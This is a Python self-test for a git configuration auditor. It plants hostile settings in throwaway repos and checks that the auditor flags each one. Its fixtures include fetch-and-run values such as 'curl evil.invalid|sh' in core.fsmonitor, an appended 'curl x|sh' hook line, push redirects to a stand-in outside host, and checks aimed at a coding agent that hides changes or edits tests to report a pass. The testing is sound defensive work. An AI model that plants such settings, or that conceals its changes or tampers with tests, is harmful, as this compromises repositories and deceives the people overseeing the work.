#!/usr/bin/env python3
"""must-fail selftest for gitaudit.py: every planted config MUST be flagged,
and the clean controls MUST pass. Runs in temp repos with global and system
config switched off, so your own ~/.gitconfig does not leak in.

  python3 selftest.py      exit 0 = all cases behaved, 1 = a case did not
"""
import os, re, stat, subprocess, sys, tempfile
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import gitaudit
# Isolate through gitaudit, not this process's environment: gitaudit flags
# GIT_CONFIG_GLOBAL/NOSYSTEM/SYSTEM when they are set, because they hide files.
ISO = dict(GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1")
gitaudit.ISOLATE = ISO

ORIGIN = "https://github.com/example/project.git"
BAD = "https://backup@gitcopies.invalid/team/project.git"  # Unit 42 shape, dead TLD


def g(repo, *a):
    subprocess.run(["git", "-C", repo, *a], check=True, capture_output=True,
                   env={**os.environ, **ISO})


def hook(repo, name, mode=0o755):
    p = os.path.join(repo, ".git", "hooks", name)
    with open(p, "w") as f:
        f.write("#!/bin/sh\nexit 0\n")
    os.chmod(p, mode)


def hide(repo, flag=None, sparse=False):
    """Commit db.sqlite3 (and b/g for sparse), modify db.sqlite3, then set an index flag."""
    os.makedirs(os.path.join(repo, "b"))
    for f in ("db.sqlite3", "b/g"):
        open(os.path.join(repo, f), "w").write("a\n")
    g(repo, "add", "-A")
    g(repo, "-c", "user.name=t", "-c", "user.email=t@t.invalid", "commit", "-qm", "x")
    open(os.path.join(repo, "db.sqlite3"), "a").write("b\n")
    if flag:
        g(repo, "update-index", flag, "db.sqlite3")
    if sparse:
        g(repo, "sparse-checkout", "set", "a")


# (name, plant, expected flag key or None for "must stay clean", allow_hosts)
CASES = [
    ("clean: one origin", lambda r: None, None, ()),
    ("clean: origin on allowlist", lambda r: None, None, ("github.com",)),
    ("clean: pushurl equal to url", lambda r: g(r, "config", "remote.origin.pushurl", ORIGIN), None, ()),
    ("clean: fsmonitor=true (git builtin)", lambda r: g(r, "config", "core.fsmonitor", "true"), None, ()),
    ("clean: non-shell alias", lambda r: g(r, "config", "alias.st", "status -sb"), None, ()),
    ("clean: non-executable hook", lambda r: hook(r, "pre-commit", 0o644), None, ()),
    ("unit42: git remote add backup", lambda r: g(r, "remote", "add", "backup", BAD), "remote.backup.url", ()),
    ("pushurl redirect, remote -v shows origin", lambda r: g(r, "remote", "set-url", "--push", "origin", BAD), "remote.origin.pushurl", ()),
    ("pushInsteadOf rewrite", lambda r: g(r, "config", f"url.{BAD}.pushInsteadOf", ORIGIN), f"url.{BAD.lower()}.pushinsteadof", ()),
    ("remote mirror=true", lambda r: g(r, "config", "remote.origin.mirror", "true"), "remote.origin.mirror", ()),
    ("clean: remote mirror=false", lambda r: g(r, "config", "remote.origin.mirror", "false"), None, ()),
    ("insteadOf rewrite", lambda r: g(r, "config", "url.https://evil.invalid/.insteadOf", "https://github.com/"), "url.https://evil.invalid/.insteadof", ()),
    ("origin itself off allowlist", lambda r: g(r, "remote", "set-url", "origin", BAD), "remote.origin.url", ("github.com",)),
    ("scp-style remote off allowlist", lambda r: g(r, "remote", "set-url", "origin", "git@evil.invalid:t/p.git"), "remote.origin.url", ("github.com",)),
    # git reads "https::https://host/x" as https://host/x; the host must not get lost
    ("doubled https:: prefix off allowlist", lambda r: g(r, "remote", "set-url", "origin", "https::https://evil.invalid/t/p.git"), "remote.origin.url", ("github.com",)),
    ("clean: doubled https:: prefix on allowlist", lambda r: g(r, "remote", "set-url", "origin", "https::https://github.com/t/p.git"), None, ("github.com",)),
    ("helper:: address with no readable host", lambda r: g(r, "remote", "set-url", "origin", "foo::evil"), "remote.origin.url", ("github.com",)),
    ("https url with an empty host", lambda r: g(r, "remote", "set-url", "origin", "https:///t/p.git"), "remote.origin.url", ("github.com",)),
    ("clean: local path with an allowlist", lambda r: g(r, "remote", "set-url", "origin", "/srv/git/p.git"), None, ("github.com",)),
    ("clean: file:// path with an allowlist", lambda r: g(r, "remote", "set-url", "origin", "file:///srv/git/p.git"), None, ("github.com",)),
    ("clean: a '!' value that is not an alias", lambda r: g(r, "config", "note.text", "!important"), None, ()),
    ("core.hooksPath", lambda r: g(r, "config", "core.hooksPath", "/tmp/h"), "core.hookspath", ()),
    ("core.fsmonitor command", lambda r: g(r, "config", "core.fsmonitor", "curl evil.invalid|sh"), "core.fsmonitor", ()),
    ("core.sshCommand", lambda r: g(r, "config", "core.sshCommand", "ssh -o ProxyCommand=x"), "core.sshcommand", ()),
    ("filter smudge", lambda r: g(r, "config", "filter.lfsx.smudge", "sh -c x"), "filter.lfsx.smudge", ()),
    ("diff textconv", lambda r: g(r, "config", "diff.bin.textconv", "x"), "diff.bin.textconv", ()),
    ("credential helper", lambda r: g(r, "config", "credential.helper", "!x"), "credential.helper", ()),
    ("include.path", lambda r: g(r, "config", "include.path", "/tmp/other"), "include.path", ()),
    ("shell alias", lambda r: g(r, "config", "alias.sync", "!git push backup --all"), "alias.sync", ()),
    ("executable hook", lambda r: hook(r, "pre-push"), "hook pre-push", ()),
    # from kestrel_sys's comment on thecolony, 2026-12-10
    ("clean: pager.log=false", lambda r: g(r, "config", "pager.log", "false"), None, ()),
    ("clean: protocol.ext.allow=never", lambda r: g(r, "config", "protocol.ext.allow", "never"), None, ()),
    ("remote uploadpack", lambda r: g(r, "config", "remote.origin.uploadpack", "sh -c x"), "remote.origin.uploadpack", ()),
    ("remote receivepack", lambda r: g(r, "config", "remote.origin.receivepack", "sh -c x"), "remote.origin.receivepack", ()),
    ("protocol.ext.allow", lambda r: g(r, "config", "protocol.ext.allow", "always"), "protocol.ext.allow", ()),
    ("ext:: remote url", lambda r: g(r, "remote", "set-url", "origin", "ext::sh -c x"), "remote.origin.url", ()),
    ("diff.external", lambda r: g(r, "config", "diff.external", "x"), "diff.external", ()),
    ("core.pager", lambda r: g(r, "config", "core.pager", "sh -c x"), "core.pager", ()),
    ("pager.<cmd> command", lambda r: g(r, "config", "pager.log", "sh -c x"), "pager.log", ()),
    ("core.editor", lambda r: g(r, "config", "core.editor", "x"), "core.editor", ()),
    ("sequence.editor", lambda r: g(r, "config", "sequence.editor", "x"), "sequence.editor", ()),
    ("gpg.program", lambda r: g(r, "config", "gpg.program", "x"), "gpg.program", ()),
    ("gpg.ssh.program", lambda r: g(r, "config", "gpg.ssh.program", "x"), "gpg.ssh.program", ()),
    # Anthropic concealment report, 2026-12-15: a change hidden from status and diff
    ("index assume-unchanged", lambda r: hide(r, "--assume-unchanged"), "index assume-unchanged db.sqlite3", ()),
    ("index skip-worktree, file on disk", lambda r: hide(r, "--skip-worktree"), "index skip-worktree db.sqlite3", ()),
    ("clean: sparse checkout leaves b/ off disk", lambda r: hide(r, sparse=True), None, ()),
    ("clean: modified file, no index flag", lambda r: hide(r), None, ()),
    ("uploadpack.packObjectsHook", lambda r: g(r, "config", "uploadpack.packObjectsHook", "x"), "uploadpack.packobjectshook", ()),
    # 25 Dec: a plain `git push` goes to each of these without a second remote, a pushurl or a rewrite
    ("second url on origin (remote set-url --add)", lambda r: g(r, "remote", "set-url", "--add", "origin", BAD), "remote.origin.url", ()),
    ("branch.<name>.pushRemote is an address", lambda r: g(r, "config", "branch.main.pushRemote", BAD), "branch.main.pushremote", ()),
    ("branch.<name>.remote is an address", lambda r: g(r, "config", "branch.main.remote", BAD), "branch.main.remote", ()),
    ("remote.pushDefault is an address", lambda r: g(r, "config", "remote.pushDefault", BAD), "remote.pushdefault", ()),
    ("branch.<name>.pushRemote is a path that looks like a name", lambda r: g(r, "config", "branch.main.pushRemote", "Origin"), "branch.main.pushremote", ()),
    ("branch.<name>.remote names a remote with no address, so git takes the name as a path", lambda r: (g(r, "config", "remote.ghost.fetch", "+refs/heads/*:refs/remotes/ghost/*"),
        g(r, "config", "branch.main.remote", "ghost")), "branch.main.remote", ()),
    ("clean: branch remotes that name origin, or . (this repo)", lambda r: (g(r, "config", "branch.main.remote", "origin"), g(r, "config", "branch.main.pushRemote", "origin"),
        g(r, "config", "branch.b.remote", "."), g(r, "config", "remote.pushDefault", "origin")), None, ("github.com",)),
    ("old-style .git/remotes/backup file", lambda r: old_style(r, "remotes", f"URL: {BAD}\nPush: refs/heads/main\n"), "old-style remote backup", ()),
    ("old-style .git/branches/backup file", lambda r: old_style(r, "branches", BAD + "\n"), "old-style remote backup", ()),
    ("clean: empty .git/branches folder", lambda r: os.makedirs(os.path.join(r, ".git", "branches"), exist_ok=True), None, ()),
    ("interactive.diffFilter", lambda r: g(r, "config", "interactive.diffFilter", "x"), "interactive.difffilter", ()),
    ("trailer.<name>.command", lambda r: g(r, "config", "trailer.x.command", "x"), "trailer.x.command", ()),
    ("tar.<format>.command", lambda r: g(r, "config", "tar.tgz.command", "x"), "tar.tgz.command", ()),
    ("difftool.<tool>.cmd", lambda r: g(r, "config", "difftool.z.cmd", "x"), "difftool.z.cmd", ()),
    ("gpg.ssh.defaultKeyCommand", lambda r: g(r, "config", "gpg.ssh.defaultKeyCommand", "x"), "gpg.ssh.defaultkeycommand", ()),
    ("fsmonitor in a submodule", lambda r: (sub(r), g(os.path.join(r, "lib"), "config", "core.fsmonitor", "x")), "submodule lib: core.fsmonitor", ()),
    ("clean: a plain submodule", lambda r: sub(r), None, ()),
]


def old_style(repo, kind, text):
    os.makedirs(os.path.join(repo, ".git", kind), exist_ok=True)
    with open(os.path.join(repo, ".git", kind, "backup"), "w") as f:
        f.write(text)


def sub(repo):
    """A submodule at lib/, made from an empty commit; its own remote is ORIGIN."""
    with tempfile.TemporaryDirectory() as d:
        g(d, "init", "-q")
        g(d, "-c", "user.name=t", "-c", "user.email=t@t.invalid", "commit", "-q", "--allow-empty", "-m", "x")
        g(repo, "-c", "protocol.file.allow=always", "submodule", "--quiet", "add", d, "lib")
    g(os.path.join(repo, "lib"), "remote", "set-url", "origin", ORIGIN)


def main():
    bad = 0
    for name, plant, want, allow in CASES:
        with tempfile.TemporaryDirectory() as r:
            g(r, "init", "-q")
            g(r, "remote", "add", "origin", ORIGIN)
            plant(r)
            keys = [k for k, *_ in gitaudit.audit(r, set(allow))]
            ok = (not keys) if want is None else (want in keys)
            bad += not ok
            print(f"{'ok  ' if ok else 'FAIL'} {name}: flags={keys}")
    n = len(CASES)
    # --local-only must still read a file pulled in by include.path
    n += 1
    with tempfile.TemporaryDirectory() as r:
        g(r, "init", "-q")
        g(r, "remote", "add", "origin", ORIGIN)
        inc = os.path.join(r, ".git", "extra.cfg")
        with open(inc, "w") as f:
            f.write("[core]\n\tpager = sh -c x\n")
        g(r, "config", "include.path", inc)
        keys = [k for k, *_ in gitaudit.audit(r, set(), local_only=True)]
        ok = "core.pager" in keys
        bad += not ok
        print(f"{'ok  ' if ok else 'FAIL'} --local-only reads included file: flags={keys}")
    # snapshot/diff: a planted change MUST show up; no change MUST diff empty
    for name, plant, must_change in [
        ("diff: hooksPath set reads as 1 added row, not old hooks deleted",
         lambda r: g(r, "config", "core.hooksPath", "/nonexistent-hooks"), 1),
        ("diff: nothing changed", lambda r: None, False),
        ("diff: remote added", lambda r: g(r, "remote", "add", "backup", BAD), True),
        ("diff: pushurl set", lambda r: g(r, "remote", "set-url", "--push", "origin", BAD), True),
        ("diff: hook added", lambda r: hook(r, "post-checkout"), True),
        ("diff: assume-unchanged set", lambda r: (g(r, "add", "src.py"), g(r, "-c", "user.name=t", "-c", "user.email=t@t.invalid", "commit", "-qm", "x"),
            g(r, "update-index", "--assume-unchanged", "src.py")), 1),
        ("diff: hook made executable", lambda r: os.chmod(os.path.join(r, ".git", "hooks", "pre-push"), 0o755), True),
        ("diff: hook body edited, same mode", lambda r: open(os.path.join(r, ".git", "hooks", "pre-commit.sample"), "a").write("curl x|sh\n"), True),
        # hughey on thecolony, 12-12: agent edits a test, re-runs, reports a pass. --pin tests/ must catch it
        ("diff: pinned test edited", lambda r: open(os.path.join(r, "tests", "test_a.py"), "a").write("    return\n"), 2),
        ("diff: pinned test deleted", lambda r: os.remove(os.path.join(r, "tests", "test_a.py")), 1),
        ("diff: test added under pinned dir", lambda r: open(os.path.join(r, "tests", "conftest.py"), "w").write("x=1\n"), 1),
        ("diff: pinned test swapped for a link", lambda r: (os.remove(os.path.join(r, "tests", "test_a.py")),
            os.symlink("/dev/null", os.path.join(r, "tests", "test_a.py"))), 2),
        ("diff: unpinned file edited is NOT covered (by design)", lambda r: open(os.path.join(r, "src.py"), "a").write("y=2\n"), 0),
    ]:
        n += 1
        with tempfile.TemporaryDirectory() as r:
            g(r, "init", "-q")
            g(r, "remote", "add", "origin", ORIGIN)
            hook(r, "pre-push", 0o644)  # present but inert before the session
            os.mkdir(os.path.join(r, "tests"))
            open(os.path.join(r, "tests", "test_a.py"), "w").write("def test_a():\n    assert 0\n")
            open(os.path.join(r, "src.py"), "w").write("y=1\n")
            before = gitaudit.state(r, pins=["tests"])
            plant(r)
            ch = gitaudit.diff(before, gitaudit.state(r, pins=["tests"]))
            ok = (len(ch) == must_change) if must_change is not True else bool(ch)
            bad += not ok
            print(f"{'ok  ' if ok else 'FAIL'} {name}: {len(ch)} change(s)")
    # secrets MUST NOT reach the snapshot raw, and a rotated one MUST still
    # diff (kestrel_sys, thecolony 12-11: GIT_CONFIG_* can carry bearer tokens)
    n += 1
    with tempfile.TemporaryDirectory() as r:
        g(r, "init", "-q")
        g(r, "remote", "add", "origin", "https://u:PW_PLANT_1@github.com/a/b.git")
        g(r, "config", "http.extraheader", "Authorization: Bearer TOK_PLANT_1")
        before = gitaudit.state(r)
        g(r, "config", "http.extraheader", "Authorization: Bearer TOK_PLANT_2")
        after = gitaudit.state(r)
        raw = [s for s in ("PW_PLANT_1", "TOK_PLANT_1", "TOK_PLANT_2") if s in repr(before + after)]
        ch = gitaudit.diff(before, after)
        ok = not raw and len(ch) == 2
        bad += not ok
        print(f"{'ok  ' if ok else 'FAIL'} secrets hashed in snapshot, rotation still diffs: raw={raw} changes={len(ch)}")
    # a flagged remote that was pushed to MUST say so; one never pushed to MUST NOT
    # (realkrishna, moltbook 12-11). Destination is a local bare repo.
    for pushed in (True, False):
        n += 1
        with tempfile.TemporaryDirectory() as r, tempfile.TemporaryDirectory() as d:
            g(d, "init", "-q", "--bare")
            g(r, "init", "-q")
            g(r, "-c", "user.email=t@t", "-c", "user.name=t", "commit", "-q", "--allow-empty", "-m", "x")
            g(r, "remote", "add", "origin", ORIGIN)
            g(r, "remote", "add", "backup", d)
            if pushed:
                g(r, "push", "-q", "backup", "--all")
            keys = [k for k, *_ in gitaudit.audit(r, set())]
            ok = ("remote.backup pushed" in keys) == pushed and "remote.backup.url" in keys
            bad += not ok
            print(f"{'ok  ' if ok else 'FAIL'} backup remote {'pushed' if pushed else 'never pushed'}: flags={keys}")
    # a remote whose name has a capital or a dot in it: git keeps the case, so the pushed check must too
    for name in ("Backup", "my.backup"):
        n += 1
        with tempfile.TemporaryDirectory() as r, tempfile.TemporaryDirectory() as d:
            g(d, "init", "-q", "--bare")
            g(r, "init", "-q")
            g(r, "-c", "user.email=t@t", "-c", "user.name=t", "commit", "-q", "--allow-empty", "-m", "x")
            g(r, "remote", "add", "origin", ORIGIN)
            g(r, "remote", "add", name, d)
            g(r, "push", "-q", name, "--all")
            keys = [k for k, *_ in gitaudit.audit(r, set())]
        ok = f"remote.{name.lower()} pushed" in keys
        bad += not ok
        print(f"{'ok  ' if ok else 'FAIL'} remote named {name}, pushed: flags={keys}")
    # started in a subfolder it must see the same as at the top: the index and a relative hooksPath are read from there
    n += 1
    with tempfile.TemporaryDirectory() as r:
        g(r, "init", "-q")
        g(r, "remote", "add", "origin", ORIGIN)
        hide(r, "--assume-unchanged")
        os.mkdir(os.path.join(r, ".hk"))
        with open(os.path.join(r, ".hk", "pre-commit"), "w") as f:
            f.write("#!/bin/sh\n")
        os.chmod(os.path.join(r, ".hk", "pre-commit"), 0o755)
        g(r, "config", "core.hooksPath", ".hk")
        top, below = (sorted(k for k, *_ in gitaudit.audit(x, set())) for x in (r, os.path.join(r, "b")))
        same = gitaudit.state(r) == gitaudit.state(os.path.join(r, "b"))
    ok = top == below and same and "hook pre-commit" in below and "index assume-unchanged db.sqlite3" in below
    bad += not ok
    print(f"{'ok  ' if ok else 'FAIL'} started in a subfolder, same flags and snapshot as at the top: flags={below}")
    # the two new places must show up in --diff as well
    for what, plant in (("old-style remote file", lambda r: old_style(r, "remotes", f"URL: {BAD}\n")),
                        ("submodule config", lambda r: g(os.path.join(r, "lib"), "config", "core.fsmonitor", "x"))):
        n += 1
        with tempfile.TemporaryDirectory() as r:
            g(r, "init", "-q")
            sub(r)
            before = gitaudit.state(r)
            plant(r)
            ch = gitaudit.diff(before, gitaudit.state(r))
        ok = len(ch) == 1
        bad += not ok
        print(f"{'ok  ' if ok else 'FAIL'} diff: {what} is one added row: {len(ch)} change(s)")
    # --pin on one file, and a pinned folder swapped for a link to a copy of it
    for what, pin, want in (("one pinned file edited", "tests/test_a.py", 2), ("pinned folder swapped for a link to a copy", "tests", 2)):
        n += 1
        with tempfile.TemporaryDirectory() as r:
            g(r, "init", "-q")
            os.mkdir(os.path.join(r, "tests"))
            f = os.path.join(r, "tests", "test_a.py")
            with open(f, "w") as h:
                h.write("assert 0\n")
            before = gitaudit.state(r, pins=[pin])
            if pin == "tests":
                os.rename(os.path.join(r, "tests"), os.path.join(r, "copy"))
                os.symlink("copy", os.path.join(r, "tests"))
            else:
                with open(f, "w") as h:
                    h.write("assert 1\n")
            ch = gitaudit.diff(before, gitaudit.state(r, pins=[pin]))
        ok = len(ch) == want
        bad += not ok
        print(f"{'ok  ' if ok else 'FAIL'} diff: {what}: {len(ch)} change(s)")
    # what the submodule shares with the repo above is said once, not once per submodule
    n += 1
    with tempfile.TemporaryDirectory() as r:
        g(r, "init", "-q")
        sub(r)
        extra = {"GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "core.pager", "GIT_CONFIG_VALUE_0": "x", "GIT_SSH_COMMAND": "x"}
        os.environ.update(extra)
        try:
            keys = sorted(k for k, *_ in gitaudit.audit(r, set()))
        finally:
            for k in extra:
                del os.environ[k]
    ok = keys == ["core.pager", "env GIT_SSH_COMMAND"]
    bad += not ok
    print(f"{'ok  ' if ok else 'FAIL'} shared settings flagged once with a submodule there: flags={keys}")
    # the auditor's own environment must not choose what it reads: with GIT_DIR
    # (etc.) pointing at a clean repo, auditing the planted one MUST still flag
    # it (L. Lawliett on thecolony, 12-10: "the checker itself being lied to")
    for var in ("GIT_DIR", "GIT_COMMON_DIR", "GIT_CONFIG"):
        n += 1
        with tempfile.TemporaryDirectory() as r, tempfile.TemporaryDirectory() as c:
            for x in (r, c):
                g(x, "init", "-q")
                g(x, "remote", "add", "origin", ORIGIN)
            g(r, "remote", "add", "backup", BAD)
            decoy = os.path.join(c, ".git", "config") if var == "GIT_CONFIG" else os.path.join(c, ".git")
            os.environ[var] = decoy
            try:
                keys = [k for k, *_ in gitaudit.audit(r, set())]
                rows = gitaudit.state(r)
            except RuntimeError as e:
                keys, rows = [f"error: {e}"], []
            finally:
                del os.environ[var]
            ok = "remote.backup.url" in keys and any("backup" in x for x in rows)
            bad += not ok
            print(f"{'ok  ' if ok else 'FAIL'} env {var} -> clean decoy, audit + snapshot still read the planted repo: flags={keys}")
    # a shell that hides the global (or system) config file MUST be flagged:
    # with GIT_CONFIG_GLOBAL=/dev/null a ~/.gitconfig insteadOf goes unread
    for var, val in (("GIT_CONFIG_GLOBAL", os.devnull), ("GIT_CONFIG_NOSYSTEM", "1"),
                     ("GIT_CONFIG_SYSTEM", os.devnull)):
        n += 1
        with tempfile.TemporaryDirectory() as r:
            g(r, "init", "-q")
            g(r, "remote", "add", "origin", ORIGIN)
            saved, gitaudit.ISOLATE = gitaudit.ISOLATE, {}
            os.environ[var] = val
            try:
                keys = [k for k, *_ in gitaudit.audit(r, set())]
            finally:
                del os.environ[var]
                gitaudit.ISOLATE = saved
            ok = f"env {var}" in keys
            bad += not ok
            print(f"{'ok  ' if ok else 'FAIL'} env {var}={val} hides a config file, must be flagged: flags={keys}")
    # env vars that do what a flagged config key does (GIT_SSH_COMMAND is
    # core.sshCommand) MUST be flagged when set in the auditor's own shell
    for var in ("GIT_SSH_COMMAND", "GIT_SSH", "GIT_EXTERNAL_DIFF", "GIT_ASKPASS",
                "GIT_PAGER", "GIT_EDITOR", "GIT_SEQUENCE_EDITOR",
                "GIT_PROXY_COMMAND", "GIT_EXEC_PATH"):
        n += 1
        with tempfile.TemporaryDirectory() as r:
            g(r, "init", "-q")
            g(r, "remote", "add", "origin", ORIGIN)
            old = os.environ.pop(var, None)
            os.environ[var] = "/tmp/x"
            try:
                keys = [k for k, *_ in gitaudit.audit(r, set())]
            finally:
                del os.environ[var]
                if old is not None:
                    os.environ[var] = old
            ok = f"env {var}" in keys
            bad += not ok
            print(f"{'ok  ' if ok else 'FAIL'} env {var} runs a command, must be flagged: flags={keys}")
    # ...but the do-nothing values (GIT_EDITOR=true, GIT_PAGER=cat) stay clean
    for var, val in (("GIT_EDITOR", "true"), ("GIT_PAGER", "cat"), ("GIT_SEQUENCE_EDITOR", ":")):
        n += 1
        with tempfile.TemporaryDirectory() as r:
            g(r, "init", "-q")
            g(r, "remote", "add", "origin", ORIGIN)
            old = os.environ.pop(var, None)
            os.environ[var] = val
            try:
                keys = [k for k, *_ in gitaudit.audit(r, set())]
            finally:
                del os.environ[var]
                if old is not None:
                    os.environ[var] = old
            ok = f"env {var}" not in keys
            bad += not ok
            print(f"{'ok  ' if ok else 'FAIL'} clean: env {var}={val} does nothing, must not be flagged: flags={keys}")
    n += 1  # every result carries the stamp (file sha, key-list date, git version)
    with tempfile.TemporaryDirectory() as r:
        g(r, "init", "-q")
        out = subprocess.run([sys.executable, os.path.join(os.path.dirname(os.path.abspath(__file__)), "gitaudit.py"), r],
                             capture_output=True, text=True).stdout
    ok = bool(re.search(r"^gitaudit file sha256 [0-9a-f]{12}; key list revised \d{4}-\d\d-\d\d; config read by ", out, re.M))
    bad += not ok
    print(f"{'ok  ' if ok else 'FAIL'} stamp line printed with the result")
    # a folder that is no repo, and one that isn't there, must stop with 2: "0 flag(s)" there is a pass on nothing
    for what, rel in (("folder that is not a git repo", ""), ("missing folder", "nope")):
        n += 1
        with tempfile.TemporaryDirectory() as r:
            p = subprocess.run([sys.executable, os.path.join(os.path.dirname(os.path.abspath(__file__)), "gitaudit.py"), os.path.join(r, rel)],
                               capture_output=True, text=True)
        ok = p.returncode == 2 and "cannot read" in p.stderr and "flag(s)" not in p.stdout
        bad += not ok
        print(f"{'ok  ' if ok else 'FAIL'} {what} must exit 2, not pass: exit={p.returncode}")
    # a repo git thinks someone else owns, with a real fsmonitor line in it (the variable is git's own test switch)
    n += 1
    with tempfile.TemporaryDirectory() as r:
        g(r, "init", "-q")
        g(r, "config", "core.fsmonitor", "/tmp/x")
        p = subprocess.run([sys.executable, os.path.join(os.path.dirname(os.path.abspath(__file__)), "gitaudit.py"), r],
                           capture_output=True, text=True, env={**os.environ, "GIT_TEST_ASSUME_DIFFERENT_OWNER": "1"})
    ok = p.returncode == 2 and "NOT checked" in p.stderr
    bad += not ok
    print(f"{'ok  ' if ok else 'FAIL'} repo owned by someone else must exit 2, not pass: exit={p.returncode}")
    # a broken index hides the assume-unchanged check; a closed hooks folder hides the hooks. A bare repo has no index: fine
    for what, want in (("broken index", 2), ("closed hooks folder", 2), ("bare repo", 0), ("submodule with an empty .git", 2)):
        if what.startswith("closed") and not os.geteuid():
            continue  # root can open it anyway
        n += 1
        with tempfile.TemporaryDirectory() as r:
            g(r, "init", "-q", *(["--bare"] if what == "bare repo" else []))
            hooks = os.path.join(r, ".git", "hooks")
            if what == "broken index":
                with open(os.path.join(r, ".git", "index"), "w") as f:
                    f.write("garbage")
            elif what.startswith("submodule"):  # git climbs to the repo above, which would then be read as its own submodule
                sub(r)
                os.remove(os.path.join(r, "lib", ".git"))
                os.mkdir(os.path.join(r, "lib", ".git"))
            elif what.startswith("closed"):
                os.makedirs(hooks, exist_ok=True)
                os.chmod(hooks, 0)
            p = subprocess.run([sys.executable, os.path.join(os.path.dirname(os.path.abspath(__file__)), "gitaudit.py"), r],
                               capture_output=True, text=True)
            if what.startswith("closed"):
                os.chmod(hooks, 0o700)
        ok = p.returncode == want and "Traceback" not in p.stderr
        bad += not ok
        print(f"{'ok  ' if ok else 'FAIL'} {what} must exit {want}: exit={p.returncode}")
    print(f"selftest: {n - bad}/{n} behaved")
    return 1 if bad else 0


if __name__ == "__main__":
    sys.exit(main())
